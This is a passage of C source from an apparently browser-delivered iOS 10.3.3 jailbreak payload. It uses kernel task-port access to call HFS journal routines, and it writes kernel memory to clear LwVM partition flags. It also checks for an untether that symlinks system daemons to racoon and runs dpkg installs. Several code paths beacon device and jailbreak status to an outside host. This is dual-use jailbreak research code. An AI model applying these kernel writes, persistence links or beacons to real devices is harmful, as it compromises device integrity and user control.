        /* Unjournaled commit path: the journal is structurally dead
           (end_transaction fails blockmapping through the journal-file
           VNOPs before any I/O), so it is detached for this boot and the
           commit goes straight through the no-journal branches that the
           source confirms inside hfs_flushvolumeheader and hfs_flush.
           The journal-healthy gate does not apply here.  The volume-header
           flush keeps the hfs_lock_global bracket the proven journaled
           path used; hfs_flush(5) takes its own lock (it was called
           unlocked there). */
        uint32_t lk = kx_call((ks + 0x8118ec40u) | 1u, hfsmp, 1, 0, 0, 0, 0, 0);
        uint32_t vh = kx_call((ks + 0x811801c4u) | 1u, hfsmp, 1, 0, 0, 0, 0, 0);
        uint32_t ul = kx_call((ks + 0x8118eb58u) | 1u, hfsmp, 0, 0, 0, 0, 0, 0);
        uint32_t fl5 = kx_call((ks + 0x8118f7ccu) | 1u, hfsmp, 5, 0, 0, 0, 0, 0);
        tf_read_journal(tp, hfsmp, &b);
        tf_journal_state_log(phase, "post", &b);
        snprintf(l, sizeof l,
                 "commit %s: unjournaled lock=%u vh=%u unlock=%u full=%u",
                 phase, lk, vh, ul, fl5);
        tf_mlog(l);
        if (vh != 0 || fl5 != 0) return -2;
        return 0;
    }
    if (!tf_journal_healthy(&a)) return -1;
    uint32_t lk = kx_call((ks + 0x8118ec40u) | 1u, hfsmp, 1, 0, 0, 0, 0, 0);
    uint32_t fl1 = kx_call((ks + 0x81167368u) | 1u, a.J, 3, 0, 0, 0, 0, 0);
    uint32_t ul = kx_call((ks + 0x8118eb58u) | 1u, hfsmp, 0, 0, 0, 0, 0, 0);
    uint32_t vh = 0, fl2 = 0;
    if (flush_header && fl1 == 0) {
        vh = kx_call((ks + 0x811801c4u) | 1u, hfsmp, 1, 0, 0, 0, 0, 0);
        lk = kx_call((ks + 0x8118ec40u) | 1u, hfsmp, 1, 0, 0, 0, 0, 0);
        fl2 = kx_call((ks + 0x81167368u) | 1u, a.J, 3, 0, 0, 0, 0, 0);
        ul = kx_call((ks + 0x8118eb58u) | 1u, hfsmp, 0, 0, 0, 0, 0, 0);
    }
    /* Durability tail, decoded from hfs_flush in the kernelcache: option 5
       is journal_flush plus the device dirty-buffer flush (buf_flushdirtyblks
       on hfs_devvp) - the unmount-equivalent.  A normal reboot(4) skips
       sync(), so this is the only thing pushing the journal-area and
       volume-header buffers through the driver. */
    uint32_t fl5 = 0xffffffffu;
    if (fl1 == 0)
        fl5 = kx_call((ks + 0x8118f7ccu) | 1u, hfsmp, 5, 0, 0, 0, 0, 0);
    tf_read_journal(tp, hfsmp, &b);
    tf_journal_state_log(phase, "post", &b);
    snprintf(l, sizeof l,
             "commit %s: lock=%u flush=%u vh=%u flush2=%u unlock=%u full=%u flags=0x%x abort=%u whf=%u err=%u cur=0x%x active=0x%x start=0x%x end=0x%x seq=0x%x",
             phase, lk, fl1, vh, fl2, ul, fl5, b.flags, b.aborted, b.header_failed,
             b.last_error, b.cur_tr, b.active_tr, b.start, b.end, b.sequence);
    tf_mlog(l);
    /* hfs_lock_global/hfs_unlock_global are void; their observed r0 values are
       diagnostic only.  The journal and volume-header routines return status. */
    if (fl1 != 0 || (flush_header && (vh != 0 || fl2 != 0 || fl5 != 0))) return -2;
    return tf_journal_healthy(&b) ? 0 : -3;
}

static int tf_write_file(const char *path, const void *buf, size_t len, mode_t mode)
{
    int fd = open(path, O_CREAT | O_WRONLY | O_TRUNC, mode);
    if (fd < 0) return -errno;
    tf_put(fd, buf, len);
    off_t n = lseek(fd, 0, SEEK_END);
    if (n != (off_t)len) { close(fd); return -EIO; }
    if (fchmod(fd, mode) != 0 || fsync(fd) != 0) { int e = -errno; close(fd); return e; }
    if (close(fd) != 0) return -errno;
    return 0;
}

/* One marker file per phase, before and after every risky step, under the
   media partition (its journal is healthy, so these survive the reboot and
   name the death phase on the next AFC read).  The phase name is mirrored
   into the log.  Marker failure is logged, never fatal. */
static void tf_mark(const char *phase, const char *when)
{
    char l[160], path[192], body[64];
    mkdir("/var/mobile/Media/tessera-state", 0755);
    snprintf(path, sizeof path, "/var/mobile/Media/tessera-state/%s.%s", phase, when);
    snprintf(body, sizeof body, "phase=%s when=%s\n", phase, when);
    int r = tf_write_file(path, body, strlen(body), 0666);
    snprintf(l, sizeof l, "phase %s %s mark=%d", phase, when, r);
    tf_mlog(l);
}

static int tf_link_is(const char *path, const char *want)
{
    char b[256];
    ssize_t n = readlink(path, b, sizeof b - 1);
    if (n <= 0) return 0;
    b[n] = 0;
    return strcmp(b, want) == 0;
}

static int tf_validate_procyon_data(void)
{
    return access("/var/root/procyon/stage1/part1.conf", R_OK) == 0 &&
           access("/var/root/procyon/stage2", X_OK) == 0 &&
           access("/var/root/procyon/stage3.bin", X_OK) == 0 &&
           access("/var/root/procyon/backup/wifiFirmwareLoaderLegacy", X_OK) == 0 &&
           access("/var/root/procyon/backup/backboardd", X_OK) == 0 &&
           access("/var/root/procyon/backup/racoon.conf", R_OK) == 0;
}

static int tf_validate_procyon_links(void)
{
    return tf_link_is("/usr/libexec/wifiFirmwareLoaderLegacy", "/usr/sbin/racoon") &&
           tf_link_is("/etc/racoon/racoon.conf", "/var/root/procyon/stage1/part1.conf");
}

static int tf_validate_procyon(void)
{
    return tf_validate_procyon_data() && tf_validate_procyon_links();
}

static void tf_extract_log(const char *phase, int rc, int errors_before,
                           int fsync_before)
{
    char l[180];
    snprintf(l, sizeof l, "extract %s: rc=%d errors=%d fsync_errors=%d",
             phase, rc, g_untar_errors - errors_before,
             g_untar_fsync_errors - fsync_before);
    tf_mlog(l);
}

static int tf_fail(int code, const char *phase)
{
    char l[180];
    tf_mark(phase, "fail");
    snprintf(l, sizeof l, "ABORT phase=%s code=%d errno=%d (reboot 0)", phase, code, errno);
    tf_mlog(l);
    /* Report 156: aborts end with a clean reboot(0) - the data volume
       unmounts normally, so the markers, the log and the half-done state
       are exactly what the next boot reads.  reboot(4) is reserved for the
       fully verified success path. */
    kx_term();
    sleep(1);
    reboot(0);
    while (1) sleep(1);
    return code;
}

#if TESSERA_IOPROBE
static void tf_cfval(CFTypeRef v, char *out, size_t n)
{
    out[0] = 0;
    if (!v) return;
    unsigned long tid = CFGetTypeID(v);
    if (tid == CFStringGetTypeID())
        CFStringGetCString(v, out, (long)n, TESSERA_CFUTF8);
    else if (tid == CFBooleanGetTypeID())
        snprintf(out, n, "%d", CFBooleanGetValue(v) ? 1 : 0);
    else if (tid == CFNumberGetTypeID()) {
        long long x = 0;
        CFNumberGetValue(v, kCFNumberSInt64Type, &x);
        snprintf(out, n, "0x%llx", x);
    } else if (tid == CFDataGetTypeID()) {
        CFIndex len = CFDataGetLength(v);
        const UInt8 *p = CFDataGetBytePtr(v);
        snprintf(out, n, "data[%ld] %02x%02x%02x%02x", (long)len,
                 len > 0 ? p[0] : 0, len > 1 ? p[1] : 0,
                 len > 2 ? p[2] : 0, len > 3 ? p[3] : 0);
    } else
        snprintf(out, n, "type=%lu", tid);
}

static void tf_ioprobe_props(io_service_t obj, const char *tag, int depth)
{
    char l[300], val[120], keybuf[96];
    CFMutableDictionaryRef props = 0;
    kern_return_t kr = IORegistryEntryCreateCFProperties(obj, &props, kCFAllocatorDefault, 0);
    if (kr != KERN_SUCCESS || !props) {
        snprintf(l, sizeof l, "ioprobe %s d=%d props kr=0x%x", tag, depth, kr);
        tf_mlog(l);
        return;
    }
    long n = CFDictionaryGetCount(props);
    if (n > 0 && n < 200) {
        const void **keys = malloc((size_t)n * sizeof(void *));
        const void **vals = malloc((size_t)n * sizeof(void *));
        if (keys && vals) {
            CFDictionaryGetKeysAndValues(props, keys, vals);
            for (long i = 0; i < n; i++) {
                keybuf[0] = 0;
                if (CFGetTypeID(keys[i]) == CFStringGetTypeID())
                    CFStringGetCString((CFStringRef)keys[i], keybuf, sizeof keybuf, TESSERA_CFUTF8);
                tf_cfval((CFTypeRef)vals[i], val, sizeof val);
                snprintf(l, sizeof l, "ioprobe %s d=%d prop %s=%s", tag, depth, keybuf, val);
                tf_mlog(l);
            }
        }
        free(keys); free(vals);
    } else {
        snprintf(l, sizeof l, "ioprobe %s d=%d props count=%ld", tag, depth, n);
        tf_mlog(l);
    }
    CFRelease(props);
}

static void tf_ioprobe_tree(io_service_t start, const char *tag)
{
    char l[200], cls[128], nm[128];
    io_service_t cur = start;
    for (int d = 0; d < 8 && cur; d++) {
        memset(cls, 0, sizeof cls);
        memset(nm, 0, sizeof nm);
        IOObjectGetClass(cur, cls);
        IORegistryEntryGetName(cur, nm);
        snprintf(l, sizeof l, "ioprobe %s d=%d cls='%s' name='%s'", tag, d, cls, nm);
        tf_mlog(l);
        tf_ioprobe_props(cur, tag, d);
        io_service_t par = 0;
        kern_return_t gr = IORegistryEntryGetParentEntry(cur, "IOService", &par);
        IOObjectRelease(cur);
        cur = 0;
        if (gr != KERN_SUCCESS) break;
        cur = par;
    }
    if (cur) IOObjectRelease(cur);
}

static void tf_ioprobe_sweep(const char *cls)
{
    char l[180];
    io_iterator_t it = 0;
    kern_return_t kr = IOServiceGetMatchingServices(kIOMasterPortDefault,
                           IOServiceMatching(cls), &it);
    snprintf(l, sizeof l, "ioprobe sweep %s kr=0x%x", cls, kr);
    tf_mlog(l);
    if (kr != KERN_SUCCESS) return;
    io_service_t m;
    int n = 0;
    while ((m = IOIteratorNext(it))) {
        tf_ioprobe_tree(m, cls);
        IOObjectRelease(m);
        if (++n >= 8) break;
    }
    IOObjectRelease(it);
    snprintf(l, sizeof l, "ioprobe sweep %s count=%d", cls, n);
    tf_mlog(l);
}

static void tf_ioprobe_all(void)
{
    char l[200], bsd[64];
    io_iterator_t it = 0;
    kern_return_t kr = IOServiceGetMatchingServices(kIOMasterPortDefault,
                           IOServiceMatching("IOMedia"), &it);
    snprintf(l, sizeof l, "ioprobe: match kr=0x%x", kr);
    tf_mlog(l);
    if (kr != KERN_SUCCESS) return;
    io_service_t m;
    while ((m = IOIteratorNext(it))) {
        bsd[0] = 0;
        CFStringRef key = CFStringCreateWithCString(kCFAllocatorDefault, "BSD Name", TESSERA_CFUTF8);
        if (key) {
            CFTypeRef v = IORegistryEntryCreateCFProperty(m, key, kCFAllocatorDefault, 0);
            if (v) {
                if (CFGetTypeID(v) == CFStringGetTypeID())
                    CFStringGetCString(v, bsd, sizeof bsd, TESSERA_CFUTF8);
                CFRelease(v);
            }
            CFRelease(key);
        }
        snprintf(l, sizeof l, "ioprobe media name='%s'", bsd[0] ? bsd : "?");
        tf_mlog(l);
        if (strcmp(bsd, "disk0") == 0 || strcmp(bsd, "disk0s1") == 0 ||
            strcmp(bsd, "disk0s1s1") == 0 || strcmp(bsd, "disk0s1s2") == 0)
            tf_ioprobe_tree(m, bsd);
        IOObjectRelease(m);
    }
    IOObjectRelease(it);
    static const char *classes[] = {
        "LightweightVolumeManager", "LwVMMedia", "LwVMMediaBSDClient",
        "IOBlockStorageDriver", "IOFlashStorageDevice", "AppleIOPFMI",
        "AppleS5L8950XDIO", "IOMediaBSDClient"
    };
    for (unsigned i = 0; i < sizeof classes / sizeof classes[0]; i++)
        tf_ioprobe_sweep(classes[i]);
}
#endif

#if TESSERA_CHAINPROBE
static void tf_chainprobe(uint32_t tp)
{
    char l[260], bsd[64];
    io_iterator_t it = 0;
    if (IOServiceGetMatchingServices(kIOMasterPortDefault,
            IOServiceMatching("IOMedia"), &it) != KERN_SUCCESS) return;
    io_service_t m;
    while ((m = IOIteratorNext(it))) {
        bsd[0] = 0;
        CFStringRef key = CFStringCreateWithCString(kCFAllocatorDefault, "BSD Name", TESSERA_CFUTF8);
        if (key) {
            CFTypeRef v = IORegistryEntryCreateCFProperty(m, key, kCFAllocatorDefault, 0);
            if (v) {
                if (CFGetTypeID(v) == CFStringGetTypeID())
                    CFStringGetCString(v, bsd, sizeof bsd, TESSERA_CFUTF8);
                CFRelease(v);
            }
            CFRelease(key);
        }
        if (strcmp(bsd, "disk0s1s1") != 0 && strcmp(bsd, "disk0s1s2") != 0) {
            IOObjectRelease(m);
            continue;
        }
        uintptr_t pk = find_port(m, task_self_addr());
        uint32_t obj = pk >= 0x80000000u ? (uint32_t)kread_uintptr(pk + 0x48) : 0;
        snprintf(l, sizeof l, "chainprobe %s obj=0x%x", bsd, obj);
        tf_mlog(l);
        if (obj >= 0x80000000u) {
            unsigned char mb[0x120];
            memset(mb, 0, sizeof mb);
            if (kread(obj, mb, sizeof mb) == (size_t)sizeof mb) {
                for (int row = 0; row < 0x120; row += 16) {
                    snprintf(l, sizeof l,
                             "chainprobe %s %02x: %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x",
                             bsd, row, mb[row],mb[row+1],mb[row+2],mb[row+3],
                             mb[row+4],mb[row+5],mb[row+6],mb[row+7],
                             mb[row+8],mb[row+9],mb[row+10],mb[row+11],
                             mb[row+12],mb[row+13],mb[row+14],mb[row+15]);
                    tf_mlog(l);
                }
            }
        }
        io_service_t cur = m;   /* retained handle */
        for (int d = 0; d < 6 && cur; d++) {
            char cls[128];
            memset(cls, 0, sizeof cls);
            IOObjectGetClass(cur, cls);
            uint32_t o = 0;
            uintptr_t p2 = find_port(cur, task_self_addr());
            if (p2 >= 0x80000000u) o = (uint32_t)kread_uintptr(p2 + 0x48);
            snprintf(l, sizeof l, "chainprobe %s d=%d cls='%s' obj=0x%x", bsd, d, cls, o);
            tf_mlog(l);
            if (o >= 0x80000000u &&
                (strstr(cls, "Volume") || strstr(cls, "LwVM") || strstr(cls, "Partition"))) {
                uint32_t vo = 0;
                if (kvread32(tp, o + 0x104, &vo) == 0 && vo >= 0x80000000u) {
                    unsigned char vb[0x80];
                    memset(vb, 0, sizeof vb);
                    if (kread(vo, vb, sizeof vb) == (size_t)sizeof vb) {
                        snprintf(l, sizeof l, "chainprobe %s d=%d vol=0x%x b20=%u vt=%08x",
                                 bsd, d, vo, vb[0x20], *(uint32_t *)vb);
                        tf_mlog(l);
                        for (int row = 0; row < 0x80; row += 16) {
                            snprintf(l, sizeof l,
                                     "chainprobe vol %s %02x: %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x",
                                     bsd, row, vb[row],vb[row+1],vb[row+2],vb[row+3],
                                     vb[row+4],vb[row+5],vb[row+6],vb[row+7],
                                     vb[row+8],vb[row+9],vb[row+10],vb[row+11],
                                     vb[row+12],vb[row+13],vb[row+14],vb[row+15]);
                            tf_mlog(l);
                        }
                    }
                }
            }
            if (o >= 0x80000000u) {
                unsigned char cb[0x200];
                memset(cb, 0, sizeof cb);
                if (kread(o, cb, sizeof cb) == (size_t)sizeof cb) {
                    for (int row = 0; row < 0x200; row += 16) {
                        snprintf(l, sizeof l,
                                 "chainprobe obj %s d=%d %02x: %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x",
                                 bsd, d, row, cb[row],cb[row+1],cb[row+2],cb[row+3],
                                 cb[row+4],cb[row+5],cb[row+6],cb[row+7],
                                 cb[row+8],cb[row+9],cb[row+10],cb[row+11],
                                 cb[row+12],cb[row+13],cb[row+14],cb[row+15]);
                        tf_mlog(l);
                    }
                }
            }
            io_service_t par = 0;
            kern_return_t gr = IORegistryEntryGetParentEntry(cur, "IOService", &par);
            IOObjectRelease(cur);
            cur = 0;
            if (gr != KERN_SUCCESS) break;
            cur = par;
        }
        if (cur) IOObjectRelease(cur);
    }
    IOObjectRelease(it);
}
#endif

static int tf_copy_path(const char *src, const char *dst, mode_t mode)
{
    int in = open(src, O_RDONLY);
    if (in < 0) return -1;
    int out = open(dst, O_CREAT | O_WRONLY | O_TRUNC, mode);
    if (out < 0) { close(in); return -2; }
    char b[32768]; ssize_t n; int rc = 0;
    while ((n = read(in, b, sizeof b)) > 0) {
        if (write(out, b, (size_t)n) != n) { rc = -3; break; }
    }
    if (n < 0) rc = -4;
    fsync(out);
    fchmod(out, mode);
    close(out);
    close(in);
    return rc;
}

static int tf_sha256_path(const char *path, char out[65])
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    CC_SHA256_CTX ctx;
    CC_SHA256_Init(&ctx);
    unsigned char b[65536];
    ssize_t n;
    while ((n = read(fd, b, sizeof b)) > 0)
        CC_SHA256_Update(&ctx, b, (CC_LONG)n);
    close(fd);
    if (n < 0) return -2;
    unsigned char d[32];
    CC_SHA256_Final(d, &ctx);
    for (int i = 0; i < 32; i++) sprintf(out + i * 2, "%02x", d[i]);
    out[64] = 0;
    return 0;
}

#if TESSERA_LWVMFIX
static void tf_lwvm_fix(uint32_t tp)
{
    char l[220], bsd[64];
    io_iterator_t it = 0;
    if (IOServiceGetMatchingServices(kIOMasterPortDefault,
            IOServiceMatching("IOMedia"), &it) != KERN_SUCCESS) return;
    io_service_t m;
    while ((m = IOIteratorNext(it))) {
        bsd[0] = 0;
        CFStringRef key = CFStringCreateWithCString(kCFAllocatorDefault, "BSD Name", TESSERA_CFUTF8);
        if (key) {
            CFTypeRef v = IORegistryEntryCreateCFProperty(m, key, kCFAllocatorDefault, 0);
            if (v) {
                if (CFGetTypeID(v) == CFStringGetTypeID())
                    CFStringGetCString(v, bsd, sizeof bsd, TESSERA_CFUTF8);
                CFRelease(v);
            }
            CFRelease(key);
        }
        if (strcmp(bsd, "disk0s1s1") != 0) {
            IOObjectRelease(m);
            continue;
        }
        io_service_t cur = m;
        uint32_t mgr = 0;
        for (int d = 0; d < 6 && cur; d++) {
            char cls[128];
            memset(cls, 0, sizeof cls);
            IOObjectGetClass(cur, cls);
            if (strcmp(cls, "LightweightVolumeManager") == 0) {
                uintptr_t pk = find_port(cur, task_self_addr());
                if (pk >= 0x80000000u) mgr = (uint32_t)kread_uintptr(pk + 0x48);
                break;
            }
            io_service_t par = 0;
            kern_return_t gr = IORegistryEntryGetParentEntry(cur, "IOService", &par);
            IOObjectRelease(cur);
            cur = 0;
            if (gr != KERN_SUCCESS) break;
            cur = par;
        }
        if (cur) IOObjectRelease(cur);
        snprintf(l, sizeof l, "lwvmfix: manager=0x%x", mgr);
        tf_mlog(l);
        if (mgr >= 0x80000000u) {
            uint32_t cnt = 0;
            kvread32(tp, mgr + 0x100, &cnt);
            snprintf(l, sizeof l, "lwvmfix: partition count=%u", cnt);
            tf_mlog(l);
            for (uint32_t i = 0; i < cnt && i < 8; i++) {
                uint32_t p = 0, base = 0, size = 0, fl = 0;
                if (kvread32(tp, mgr + 0x104 + i * 4, &p) != 0 || p < 0x80000000u)
                    continue;
                kvread32(tp, p + 0x0c, &base);
                kvread32(tp, p + 0x10, &size);
                kvread32(tp, p + 0x20, &fl);
                snprintf(l, sizeof l, "lwvmfix: part[%u]=0x%x base=0x%x size=0x%x b20=%u",
                         i, p, base, size, fl & 0xff);
                tf_mlog(l);
                if (base == 0x6000u && (fl & 0xff) != 0) {
                    unsigned char z = 0;
                    size_t wr = kwrite((kptr_t)(p + 0x20), &z, 1);
                    uint32_t now = 0;
                    kvread32(tp, p + 0x20, &now);
                    snprintf(l, sizeof l, "lwvmfix: CLEARED part[%u] write=%zu now=%u",
                             i, wr, now & 0xff);
                    tf_mlog(l);
                    tf_mark("lwvmfix", "cleared");
                }
            }
        }
        break;
    }
    IOObjectRelease(it);
}
#endif

__attribute__((visibility("default")))
static void tf_logtail(const char *tag, const char *path, long want)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) { char m[200]; snprintf(m, sizeof m, "%s: log %s missing errno=%d", tag, path, errno); tf_mlog(m); return; }
    off_t sz = lseek(fd, 0, SEEK_END);
    off_t off = (sz > want) ? sz - want : 0;
    lseek(fd, off, SEEK_SET);
    char b[4200];
    ssize_t rn = read(fd, b, sizeof b - 1);
    close(fd);
    if (rn < 0) rn = 0;
    b[rn] = 0;
    for (ssize_t i = 0; i < rn; i++) if (b[i] == '\n' || b[i] == '\r') b[i] = ' ';
    char m[4400];
    snprintf(m, sizeof m, "%s: tail %.4000s", tag, b);
    tf_mlog(m);
}

static int tf_purge_caches(const char *dir, const char *const *prefixes, int np)
{
    DIR *d = opendir(dir);
    if (!d) return -1;
    struct dirent *de;
    int removed = 0;
    while ((de = readdir(d)) != NULL) {
        if (de->d_name[0] == '.') continue;
        for (int i = 0; i < np; i++) {
            size_t pl = strlen(prefixes[i]);
            if (strlen(de->d_name) < pl || memcmp(de->d_name, prefixes[i], pl) != 0) continue;
            char fp[512];
            snprintf(fp, sizeof fp, "%s/%s", dir, de->d_name);
            struct stat stt;
            if (lstat(fp, &stt) == 0) {
                if (S_ISDIR(stt.st_mode)) {
                    DIR *sd = opendir(fp);
                    if (sd) {
                        struct dirent *se;
                        while ((se = readdir(sd)) != NULL) {
                            if (se->d_name[0] == '.') continue;
                            char sp[700];
                            snprintf(sp, sizeof sp, "%s/%s", fp, se->d_name);
                            if (unlink(sp) == 0) removed++;
                        }
                        closedir(sd);
                    }
                    if (rmdir(fp) == 0) removed++;
                } else if (unlink(fp) == 0) removed++;
            }
            break;
        }
    }
    closedir(d);
    return removed;
}

static int tf_http_post(const char *host, int port, const char *path, const char *body)
{
    struct addrinfo hints, *res = NULL;
    memset(&hints, 0, sizeof hints);
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    char ps[8];
    snprintf(ps, sizeof ps, "%d", port);
    if (getaddrinfo(host, ps, &hints, &res) != 0 || !res) return -1;
    int fd = socket(res->ai_family, res->ai_socktype, 0);
    if (fd < 0) { freeaddrinfo(res); return -2; }
    int rc = connect(fd, res->ai_addr, res->ai_addrlen);
    freeaddrinfo(res);
    if (rc != 0) { close(fd); return -3; }
    char req[600];
    int n = snprintf(req, sizeof req,
        "POST %s HTTP/1.0\r\nHost: %s\r\nContent-Type: text/plain\r\n"
        "Content-Length: %lu\r\nConnection: close\r\n\r\n%s",
        path, host, (unsigned long)strlen(body), body);
    ssize_t w = write(fd, req, (size_t)n);
    char buf[64];
    ssize_t rd = read(fd, buf, sizeof buf);
    close(fd);
    (void)rd;
    return (w == (ssize_t)n) ? 0 : -4;
}

static int tf_http_get(const char *host, int port, const char *path)
{
    struct addrinfo hints, *res = NULL;
    memset(&hints, 0, sizeof hints);
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    char ps[8];
    snprintf(ps, sizeof ps, "%d", port);
    if (getaddrinfo(host, ps, &hints, &res) != 0 || !res) return -1;
    int fd = socket(res->ai_family, res->ai_socktype, 0);
    if (fd < 0) { freeaddrinfo(res); return -2; }
    int rc = connect(fd, res->ai_addr, res->ai_addrlen);
    freeaddrinfo(res);
    if (rc != 0) { close(fd); return -3; }
    char req[512];
    int n = snprintf(req, sizeof req,
        "GET %s HTTP/1.0\r\nHost: %s\r\nConnection: close\r\n\r\n", path, host);
    ssize_t w = write(fd, req, (size_t)n);
    char buf[32];
    ssize_t rd = read(fd, buf, sizeof buf);
    close(fd);
    (void)rd;
    return (w == (ssize_t)n) ? 0 : -4;
}

static char *tf_beacon_path(void)
{
    static char bp[240];
    bp[0] = 0;
    if (!g_data || g_len < 8) return bp;
    unsigned off = 0;
    while (off + 4 <= g_len) {
        uint32_t nl = le32(g_data + off); off += 4;
        if (!nl || nl > 200 || off + nl + 4 > g_len) break;
        char name[201];
        memcpy(name, g_data + off, nl); name[nl] = 0; off += nl;
        uint32_t dl = le32(g_data + off); off += 4;
        if (off + dl > g_len) break;
        off += dl;
        if (strlen(name) > 7 && memcmp(name, "beacon:", 7) == 0) {
            snprintf(bp, sizeof bp, "%s", name + 7);
            break;
        }
    }
    return bp;
}

static int tf_beacon(const char *body)
{
    char *bp = tf_beacon_path();
    if (!bp[0]) return -1;
    /* "get:/log?d=<id>-jb" appends the verdict, so the console can read it
       from the public /marks channel without a token-gated beacon. */
    if (strlen(bp) > 4 && memcmp(bp, "get:", 4) == 0) {
        const char *v = "0";
        if (strstr(body, "jb=u")) v = "u";
        else if (strstr(body, "jb=1")) v = "1";
        char path[260];
        snprintf(path, sizeof path, "%s%s", bp + 4, v);
        return tf_http_get("tessera.nnx.fyi", 80, path);
    }
    return tf_http_post("tessera.nnx.fyi", 80, bp, body);
}

static int tf_run(char *const argv[], const char *logpath, int *exitcode)
{
    *exitcode = -1;
    posix_spawn_file_actions_t fa;
    posix_spawn_file_actions_init(&fa);
    if (logpath) {
        posix_spawn_file_actions_addopen(&fa, 1, logpath, O_WRONLY | O_CREAT | O_APPEND, 0644);
        posix_spawn_file_actions_addopen(&fa, 2, logpath, O_WRONLY | O_CREAT | O_APPEND, 0644);
    }
    static char *envp[] = {
        "PATH=/usr/bin:/bin:/usr/sbin:/sbin",
        "HOME=/var/root",
        "TMPDIR=/tmp",
        "DEBIAN_FRONTEND=noninteractive",
        NULL
    };
    pid_t pid = 0;
    int pr = posix_spawn(&pid, argv[0], &fa, NULL, argv, envp);
    posix_spawn_file_actions_destroy(&fa);
    if (pr != 0) return -pr;
    int ws = 0, wr = -1, spins = 0;
    while (spins < 1200) {
        wr = waitpid(pid, &ws, WNOHANG);
        if (wr == pid || (wr < 0 && errno != EINTR)) break;
        usleep(100000); spins++;
    }
    if (wr != pid) { kill(pid, SIGKILL); return -1000 - spins; }
    if (WIFEXITED(ws)) { *exitcode = WEXITSTATUS(ws); return 0; }
    if (WIFSIGNALED(ws)) { *exitcode = -WTERMSIG(ws); return 1; }
    return 2;
}

int tessera_run(unsigned char *data, unsigned len)
{
    tf_netlog_raw("boot-entry");
    tf_mlog("phase entry: begin");
    tf_mark("entry", "pre");
#if TESSERA_IOPROBE
    tf_mlog("ioprobe: begin (userland only, no tfp0)");
    tf_ioprobe_all();
    tf_mlog("ioprobe: done; holding 20s (reload the page to exit)");
    tf_mark("ioprobe", "done");
    sleep(20);
    while (1) sleep(1);   /* never return into the stale JIT stub */
#endif
    g_data = data; g_len = len;
    /* device guard: this payload only ever wrote for iPhone5,1 / 10.3.3.
       Refuse everything else before the first kernel or filesystem write. */
    {
        char model[64];
        size_t msz = sizeof model;
        if (sysctlbyname("hw.machine", model, &msz, NULL, 0) == 0 &&
            strcmp(model, "iPhone5,1") != 0) {
            char lg[160];
            snprintf(lg, sizeof lg, "guard: unsupported device %s; no writes", model);
            tf_mlog(lg);
            char body[120];
            snprintf(body, sizeof body, "jb=u model=%s", model);
            tf_beacon(body);
            while (1) sleep(1);
        }
    }
    uint32_t kb = 0, mp = 0, hfsmp = 0;
    tf_mark("root", "pre");
    mach_port_t tp = tf_root(&kb, &mp);
    if (tp == MACH_PORT_NULL) return tf_fail(-1, "root-tfp0");
    if (!mp) return tf_fail(-2, "root-mount");
    if (getuid() != 0 || geteuid() != 0) return tf_fail(-3, "root-credentials");
    tf_mark("root", "post");
    tf_mlog("phase root: tfp0, kernel credentials, and root mount verified");
    {
        char lr[96];
        snprintf(lr, sizeof lr, "boot-root tp=0x%x kb=0x%x", (unsigned)tp, (unsigned)kb);
        tf_netlog_raw(lr);
    }
#if TESSERA_NOMOUNT
    g_netlog_on = 1;
    tf_mlog("nomount: netlog on early (no mount call)");
#endif
#if TESSERA_ICONREG
    g_netlog_on = 1;
    {
        char l[900];
        {
            DIR *d = opendir("/var/mobile/Library");
            if (d) {
                char buf[600]; buf[0] = 0; struct dirent *de; int n = 0;
                while ((de = readdir(d)) != NULL) {
                    if (de->d_name[0] == '.') continue;
                    if (strstr(de->d_name, "Launch") || strstr(de->d_name, "Mobile") ||
                        strstr(de->d_name, "Cache") || strstr(de->d_name, "SpringBoard")) {
                        if (strlen(buf) + strlen(de->d_name) + 2 < sizeof buf) { strcat(buf, de->d_name); strcat(buf, " "); }
                    }
                    n++;
                }
                closedir(d);
                snprintf(l, sizeof l, "reg: lib n=%d %.560s", n, buf);
                tf_mlog(l);
            } else tf_mlog("reg: /var/mobile/Library unreadable");
        }
        {
            const char *lg = "/var/root/tessera_uicache.log";
            unlink(lg);
            int ec = -1, r;
            char *a1[] = { "/usr/bin/dpkg", "-i", "--force-depends",
                "/var/mobile/Media/debs/uikittools_1.1.12_iphoneos-arm.deb", NULL };
            r = tf_run(a1, lg, &ec);
            snprintf(l, sizeof l, "reg: dpkg uikittools r=%d exit=%d", r, ec);
            tf_mlog(l);
            struct stat stt;
            snprintf(l, sizeof l, "reg: uicache present=%d mode=%o",
                     stat("/usr/bin/uicache", &stt) == 0,
                     stat("/usr/bin/uicache", &stt) == 0 ? (unsigned)(stt.st_mode & 07777) : 0u);
            tf_mlog(l);
            ec = -1;
            char *a2[] = { "/usr/bin/uicache", NULL };
            r = tf_run(a2, lg, &ec);
            snprintf(l, sizeof l, "reg: uicache r=%d exit=%d", r, ec);
            tf_mlog(l);
            tf_logtail("reg", lg, 1400);
        }
        tf_mlog("reg: done; holding");
    }
    sleep(8);
    while (1) sleep(1);
#endif
#if TESSERA_PROBE
    g_netlog_on = 1;
    {
        char l[400];
        struct stat st;
        int dpkg = access("/usr/bin/dpkg", X_OK) == 0;
        int lc = access("/bin/launchctl", F_OK) == 0;
        int st2 = stat("/etc/racoon/stage2", &st) == 0 && st.st_size == 524288;
        int bf = access("/Applications/Breakfast.app/Info.plist", F_OK) == 0;
        uint32_t pe = 0;
        kvread32(tp, kslide_of(kb) + 0x803fe20cu, &pe);
        snprintf(l, sizeof l, "probe: dpkg=%d launchctl=%d stage2=%d breakfast=%d pe=%u",
                 dpkg, lc, st2, bf, pe);
        tf_mlog(l);
        int jb = (dpkg && st2) ? 1 : 0;
        {
            char body[160];
            snprintf(body, sizeof body, "jb=%d dpkg=%d stage2=%d breakfast=%d pe=%u",
                     jb, dpkg, st2, bf, pe);
            int hr = tf_beacon(body);
            snprintf(l, sizeof l, "probe: beacon rc=%d", hr);
            tf_mlog(l);
        }
        sleep(10);
        while (1) sleep(1);
    }
#endif
#if TESSERA_ICONFIX
    g_netlog_on = 1;
    {
        char l[700];
        const char *pref[] = {
            "com.apple.LaunchServices", "com.apple.mobile.installation.plist",
